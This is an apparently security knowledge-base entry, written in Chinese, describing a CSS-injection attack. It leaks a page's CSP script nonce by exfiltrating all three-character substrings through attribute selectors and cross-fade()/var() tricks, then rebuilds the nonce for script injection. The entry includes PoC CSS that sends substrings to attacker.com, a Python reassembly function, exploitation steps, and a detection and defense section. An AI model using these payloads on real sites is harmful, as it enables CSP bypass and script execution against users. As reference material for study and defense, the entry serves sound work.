---
id: web-generic-xs-leaks-css-nonce-substring-parallel-exfil
title: CSS 注入并行泄露 CSP nonce：全部三字符子串一次外带，cross-fade/var 汇聚后按重叠关系复原
type: scenario
domain: web
path: web/generic/xs-leaks
technique: css-nonce-substring-parallel-exfil
tags:
- web
- css-injection
- xs-leaks
- csp
- nonce
- exfiltration
- cross-fade
- substring-selector
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-12'
updated: '2026-12-13'
verification:
  verified_by: V1099
  verified_at: '2026-12-13T01:06:18+08:00'
  notes: 已对照原文第8节与图05核对：三字符子串并行、cross-fade/var 汇聚、分三份挂 script 与伪元素、重叠复原算法均一致；非自匹配候选为不同链；未实测
url: /docs/web/generic/xs-leaks/web-generic-xs-leaks-css-nonce-substring-parallel-exfil/
draft: false
kb_aliases:
- CSS 窃取 nonce
- nonce 子串并行外带
- cross-fade 汇聚外带
- CSS 属性子串选择器并行泄露
- nonce 重叠复原
---

## 一句话结论

当 CSP 的 `style-src` 允许某个外部 CDN（等于允许任意外部样式）而 `script-src` 依赖 nonce 时，可用 CSS 属性子串选择器把页面上的 nonce 拆成全部三字符连续子串并行外带：每条 `script[nonce*="<子串>"]{--x:url(...)}` 命中即产生唯一回连，再用 `cross-fade()` 或 `var(--x, none)` 把大量唯一 URL 汇聚到少数可见元素上避免被覆盖；攻击者收集全部子串后按“前串后两字符 = 后串前两字符”的重叠关系拼接，复原完整 nonce，最后用该 nonce 注入 script 执行代码。

## 原理

- **为什么不能逐前缀爆破**：nonce 长度通常 32+，逐位前缀爆破每轮都要重新评估页面；当 CSP 只允许特定 CDN 的样式而禁止 `@import` 递归，或页面无法反复重载时，逐位推进不可行。把 nonce 切成所有长度为 3 的子串（长度 L 产生 L-2 个），一次注入即可拿到全部子串候选。
- **子串选择器**：`script[nonce*="abc"]` 匹配 nonce 属性含 `abc` 的 script。为字符集每种子串组合（如 36 字符集共 36^3 = 46656 条）各生成一条规则，命中时定义唯一 URL。
- **为什么要汇聚**：CSS 对同一元素的同一属性多次命中只保留最后一个声明，其余命中 URL 不会发请求。`cross-fade(a, b, 50%)` 可把多个图片层叠加成一个 `background-image` 值；`var(--x, none)` 列表则可把多个候选 URL 作为 `background` 的多重背景并列。两种方式都能让所有命中 URL 都被浏览器请求。
- **分散元素**：数万条规则全部作用于同一元素可能导致 Chromium 渲染崩溃/丢请求，可把规则分成三份，分别挂到 `script{background-image}`、`script::before`、`script::after`（或不同属性）上，并给伪元素 `content:'a';display:block` 使其渲染。
- **复原算法**：每个三字符子串携带两个边（前两字符、后两字符）。在所有子串中找“开头”——其前两字符不出现在任何其他子串的末尾——以此为起点，反复找“前两字符等于当前末尾两字符”的子串接到后面，直到所有子串用完（存在歧义时回溯）。复原后可校验长度/格式（如 UUID 的连字符位置）再用于构造 `<script nonce=...>`。

## 触发条件

- 存在 HTML/CSS 注入点，可插入样式规则（富文本、邮件模板、可定制的主题 CSS 等）。
- CSP 形如 `style-src 'unsafe-inline' https://cdn.example`：允许任意外部样式，但 script 仅允许携带正确 nonce 的内联脚本。
- nonce 以属性形式出现在可被选择器匹配的元素上（通常是 `script[nonce]`）。
- 受害者使用 Chromium（`cross-fade`/自定义属性/属性选择器行为一致）；`img-src` 或 `default-src` 允许攻击者域名的图片请求。
- 攻击者能注入携带被盗 nonce 的 script（HTML 注入已具备时，nonce 泄露即等价于脚本执行）。

## 利用步骤

1. 确定 nonce 字符集与长度（如小写字母+数字共 36 字符、UUID 含连字符），枚举全部三字符子串。
2. 为每个子串生成条件规则并收集唯一 URL；按三种方式汇总：
   - cross-fade：`script[nonce*="abc"]{--abc:url(//attacker/abc)}`，再在 `script`/`::before`/`::after` 上用嵌套 `cross-fade(var(--abc,none), var(--bcd,none), 50%)` 组装。
   - var 列表：`:has(script[nonce*="abc"]){--tosend-abc:url(...x=abc)}`，再给可见元素 `background: var(--tosend-abc, none), var(--tosend-bcd, none), ...`。
3. 规则量过大时分成三份，分别作用于 `script`、`script::before`、`script::after`，避免同一元素规则过多被浏览器丢弃或崩溃。
4. 受害者访问页面后收集回连，得到命中子串集合（通常约 L-2 条）。
5. 用重叠关系（前串末两字符与后串首两字符相等）拼接复原 nonce；按已知格式校验并修正歧义。
6. 用复原的 nonce 构造 `<script nonce="<nonce>">...payload...</script>` 完成脚本执行。

## PoC

```css
/* 每个三字符子串一条规则，命中即产生唯一回连 */
script[nonce*="abc"] { --abc: url("//attacker.com/leak?q=abc") }
script[nonce*="bcd"] { --bcd: url("//attacker.com/leak?q=bcd") }
/* ... 字符集全量 ... */

/* 方式一：cross-fade 汇聚（分三份挂在 script / ::before / ::after 上） */
script { display: block;
  background-image: cross-fade(var(--abc, none), var(--bcd, none), 50%);
}
script:before { content: 'a'; display: block;
  background-image: cross-fade(/* 第二批变量 */);
}
script:after { content: 'a'; display: block;
  background-image: cross-fade(/* 第三批变量 */);
}
```

```css
/* 方式二：var() 多重背景并列汇聚 */
:has(script[nonce*="abc"]) { --tosend-abc: url(https://attacker.com/?x=abc); }
:has(script[nonce*="bcd"]) { --tosend-bcd: url(https://attacker.com/?x=bcd); }
/* ... */
input { background: var(--tosend-abc, none), var(--tosend-bcd, none) /*, ... */; }
```

```python
# 重叠拼接复原（示意）：3 字符子串，前串末两字符 == 后串首两字符
def merge(substrs):
    subs = list(substrs)
    # 找开头：其前两字符不作为任何其他子串的末两字符出现
    start = next(s for s in subs if not any(o[-2:] == s[:2] for o in subs if o != s))
    subs.remove(start)
    out = start
    while subs:
        nxt = next(s for s in subs if s[:2] == out[-2:])
        subs.remove(nxt)
        out += nxt[-1]
    return out
```

## 变体与关联

- 变体：子串长度 2 时规则更少但歧义更多；长度 3 是「规则量/可拼接性」的常用折中；固定格式（UUID 连字符位置）可先分段再拼。
- 变体：`cross-fade()` 与 `var()` 列表可互换，前者对 Chromium 内核都可用，后者更短且利于分批。
- 关联：`[[web-generic-xs-leaks-css-custom-property-var-fallback-exfil]]`（var() 条件请求 gadget 的基础版）；`[[web-generic-xs-leaks-css-attribute-selector-exfil]]`（属性选择器外带原语）。
- 关联：`[[web-generic-xs-leaks-css-pattern-valid-frame-counting-token]]`（CSP 禁止外部请求时改用帧计数 oracle）。
- 边界：`style-src` 不允许任意外部样式（如仅 `'self'` 或 nonce）时链不成立；nonce 属性被服务端剥离或选择器无法匹配时失败；规则数远超浏览器处理能力时会丢命中（丢弃/崩溃不影响已发出的请求但会缺子串，复原需容错）。

## 检测与防御

- 检测：CSS 中出现大量 `[nonce*=` 属性子串选择器、`cross-fade(`、成批 `--tosend-*` 自定义属性；短时间大量样式注入与同一 IP 的成批图片回连。
- 防御：`style-src` 严格限制（`'self'` 或 nonce，不给任意 CDN/unsafe-inline）；对用户可控 CSS 做白名单；CSP 加入 `strict-dynamic`/trusted-types 降低 nonce 泄露后的利用面；敏感 nonce 不渲染在可被属性选择器匹配的元素上（或使用 auto nonce 且不暴露给不可信内容）。
